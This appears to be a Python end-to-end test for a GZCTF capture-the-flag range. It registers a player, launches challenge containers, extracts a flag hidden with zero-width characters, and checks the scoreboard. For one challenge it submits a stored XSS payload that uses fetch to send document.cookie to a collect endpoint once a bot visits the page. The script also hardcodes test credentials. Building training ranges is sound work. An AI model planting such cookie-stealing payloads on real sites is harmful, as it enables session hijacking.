import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

import argparse

_ap = argparse.ArgumentParser(description="GZCTF 容器题端到端自检")
_ap.add_argument("--base", default="http://127.0.0.1:8090")
_ap.add_argument("--game", type=int, default=0,
                 help="0=自动探测当前 DSEC 比赛")
_ap.add_argument("--user", default="dsecplayer")
_ap.add_argument("--password", default="Player@2026")
_ap.add_argument("--fresh", action="store_true", default=True,
                 help="每次注册新账号+建队，避免脏状态（默认开启）")
_ap.add_argument("--admin-password", default="Dsec@Range2026")
_A = _ap.parse_args()
if not _A.game:
    try:
        from _game import resolve_game
        _A.game = resolve_game(_A.base, _A.admin_password) or 2
    except Exception:
        _A.game = 2
BASE = _A.base.rstrip("/")
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
COOKIE: dict[str, str] = {}
sys.stdout.reconfigure(encoding="utf-8", errors="replace")


def call(path, method="GET", obj=None, timeout=120):
    body = json.dumps(obj).encode() if obj is not None else None
    h = {"Content-Type": "application/json"} if obj is not None else {}
    if COOKIE:
        h["Cookie"] = "; ".join(f"{k}={v}" for k, v in COOKIE.items())
    req = urllib.request.Request(BASE + path, data=body, method=method, headers=h)
    try:
        with OPENER.open(req, timeout=timeout) as resp:
            for sc in resp.headers.get_all("Set-Cookie") or []:
                kv = sc.split(";")[0]
                if "=" in kv:
                    k, v = kv.split("=", 1)
                    COOKIE[k.strip()] = v.strip()
            raw = resp.read().decode("utf-8", "replace")
            try:
                return resp.status, json.loads(raw)
            except Exception:
                return resp.status, raw
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", "replace")
        try:
            return exc.code, json.loads(raw)
        except Exception:
            return exc.code, raw


def get_url(url, timeout=20):
    try:
        with OPENER.open(urllib.request.Request(url), timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def post_url(url, obj, timeout=60):
    req = urllib.request.Request(url, data=json.dumps(obj).encode(), method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def create_container(cid, tries=4):
    """创建容器；GZCTF 有 10s 冷却与"已创建"两种情况，这里都处理掉。"""
    for i in range(tries):
        st, info = call(f"/api/Game/{_A.game}/Container/{cid}", "POST", {})
        if st == 200:
            return info
        msg = str(info)
        if "已经创建" in msg:
            st2, cur = call(f"/api/Game/{_A.game}/Container/{cid}")
            if st2 == 200 and isinstance(cur, dict) and cur.get("entry"):
                return cur
            call(f"/api/Game/{_A.game}/Container/{cid}", "DELETE")
            time.sleep(11)
            continue
        if "频繁" in msg or st == 429:
            print(f"     (冷却中，等待 11s 后重试 {i+1}/{tries})")
            time.sleep(11)
            continue
        break
    return {}


import random
import string


def prepare_player():
    """注册一个新账号并建队加入比赛，避免旧队伍/旧实例残留导致 500。"""
    if not _A.fresh:
        call("/api/Account/LogIn", "POST", {"userName": _A.user, "password": _A.password})
        return 1
    name = "dsec" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
    st, _ = call("/api/Account/Register", "POST",
                 {"userName": name, "password": _A.password, "email": f"{name}@dsec.local"})
    if st != 200:
        print("  ! 注册失败，回退到已有账号")
        call("/api/Account/LogIn", "POST", {"userName": _A.user, "password": _A.password})
        return 1
    call("/api/Account/LogIn", "POST", {"userName": name, "password": _A.password})
    print(f"  新选手：{name}")
    st, body = call("/api/Team", "POST", {"name": "T-" + name})
    # 注意：本文件的 call() 返回的是 (status, 已解析的 JSON)，不要再 json.loads
    team_id = body.get("id") if isinstance(body, dict) else None
    if not team_id:
        print(f"  ! 建队失败：{st} {str(body)[:120]}")
        return 1
    print(f"  队伍 id={team_id}")
    return team_id


TEAM_ID = prepare_player()
st_join, body_join = call(f"/api/Game/{_A.game}", "POST", {"teamId": TEAM_ID})
print(f"  加入比赛：{st_join} {str(body_join)[:80]}")
st, det = call(f"/api/Game/{_A.game}/Details")
flat = [c for v in (det.get("challenges") or {}).values() for c in v]
print("题目数:", len(flat))

problems = []
ok = lambda c, m: (print(f"  {'✓' if c else '✗'} {m}"), problems.append(m) if not c else None)

# ---------- A. 分析型容器：l00 ----------
ch = next(c for c in flat if str(c["title"]).startswith("l00"))
print(f"\n[A] {ch['title']}")
info = create_container(ch["id"])
print("  容器:", json.dumps(info, ensure_ascii=False))
entry = info.get("entry", "")
ok(st == 200 and bool(entry), f"容器创建成功（{entry}）")
base = "http://" + entry
for _ in range(40):
    st, page = get_url(base + "/")
    if st == 200:
        break
    time.sleep(0.5)
ok(st == 200 and "提交答案" in page and "做题台" in page, "容器任务书可访问（做题台/物料/提交）")

st, raw = get_url(base + "/files/" + urllib.parse.quote("授权与规则.md"))
clean = re.sub(r"[\u200b-\u200f\u2060-\u2064\ufeff]", "", raw)
m = re.search(r"DSEC\{[^}]{6,}\}", clean)
ok(st == 200 and m is not None, "下载物料并解出本实例 flag（零宽字符）")
flag = m.group(0) if m else ""

st, js = post_url(base + "/submit", {"answer": "DSEC{wrong}"})
ok(json.loads(js).get("ok") is False, "错误答案不返回 flag")
st, js = post_url(base + "/submit", {"answer": flag})
j = json.loads(js)
ok(j.get("ok") is True and j.get("flag"), f"提交正确答案返回 flag：{j.get('flag','')[:24]}")

st, sub = call(f"/api/Game/{_A.game}/Challenges/{ch['id']}", "POST", {"flag": j.get("flag", "")})
st2, det2 = call(f"/api/Game/{_A.game}/Details")
solved_titles = [c["title"] for v in (det2.get("challenges") or {}).values()
                 for c in v if c.get("solved")]
ok(any(str(ch["title"]) == s for s in solved_titles), f"平台记录为已解决（返回值 {sub}）")

# ---------- B. 服务型容器：l11 ----------
ch2 = next(c for c in flat if str(c["title"]).startswith("l11"))
print(f"\n[B] {ch2['title']}")
info2 = create_container(ch2["id"])
entry2 = info2.get("entry", "")
ok(st == 200 and bool(entry2), f"容器创建成功（{entry2}）")
base2 = "http://" + entry2
for _ in range(40):
    st, page2 = get_url(base2 + "/feedback")
    if st == 200:
        break
    time.sleep(0.5)
ok(st == 200 and ("反馈中心" in page2 or "意见反馈" in page2), "交互靶标可访问")
post_url(base2 + "/feedback", {"text": "<script>fetch('/collect?c='+document.cookie)</script>"})
get_url(base2 + "/bot/visit?url=/feedback")
st, col = get_url(base2 + "/collect")
m2 = re.search(r"DSEC\{[^}]{6,}\}", col)
ok(m2 is not None, "XSS 链取到注入的 flag")
if m2:
    st, sub2 = call(f"/api/Game/{_A.game}/Challenges/{ch2['id']}", "POST", {"flag": m2.group(0)})
    st3, det3 = call(f"/api/Game/{_A.game}/Details")
    solved2 = [c["title"] for v in (det3.get("challenges") or {}).values()
               for c in v if c.get("solved")]
    ok(any(str(ch2["title"]) == s for s in solved2), f"平台记录为已解决（返回值 {sub2}）")

# ---------- C. 计分板 ----------
call("/api/Account/LogOut", "POST", {})
COOKIE.clear()
call("/api/Account/LogIn", "POST", {"userName": "Admin", "password": _A.admin_password})
call(f"/api/Edit/Games/{_A.game}/Scoreboard/Flush", "POST", {})
st, sb = call(f"/api/Game/{_A.game}/Scoreboard")
items = sb.get("items") or []
print("\n[C] 计分板:", [(t.get("name"), t.get("score"), t.get("solvedCount")) for t in items])
ok(any((t.get("score") or 0) > 0 for t in items), "计分板已记录得分")

print()
if problems:
    print(f"✗ {len(problems)} 项未通过")
    sys.exit(1)
print("✓ 平台内起容器 → 打靶 → 拿 flag → 判分 全链路通过")
